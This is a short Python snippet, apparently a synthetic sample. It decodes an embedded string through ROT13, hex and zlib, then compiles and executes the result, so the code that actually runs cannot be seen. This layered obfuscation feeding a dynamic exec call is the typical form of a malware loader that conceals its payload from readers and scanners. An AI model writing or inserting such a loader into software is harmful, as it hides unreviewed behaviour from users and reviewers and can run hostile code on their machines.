import codecs, types, zlib
blob = '789p758qo10np3300p44s77p8537qo10npoq906s294n2p88p1o51549n69qsnrq35qq3n74op778soos2r02rr6onnr6r48nq654s42q720o585qq367162o433q18oo1r5n124p1os21n99r50s25q147q5pnrss1r3r150rn14ppq0n569qs2rs479no133o5r04s33q61op0q16on5p3on249o3q0pnr1qo35s5q46p3rqnos2rn65s7714r600r312r1s1q8o43o3'
raw = zlib.decompress(codecs.decode(codecs.decode(blob, 'rot_13'), 'hex'))
co = compile(raw, '<synth>', 'exec')
types.FunctionType(co, globals())()
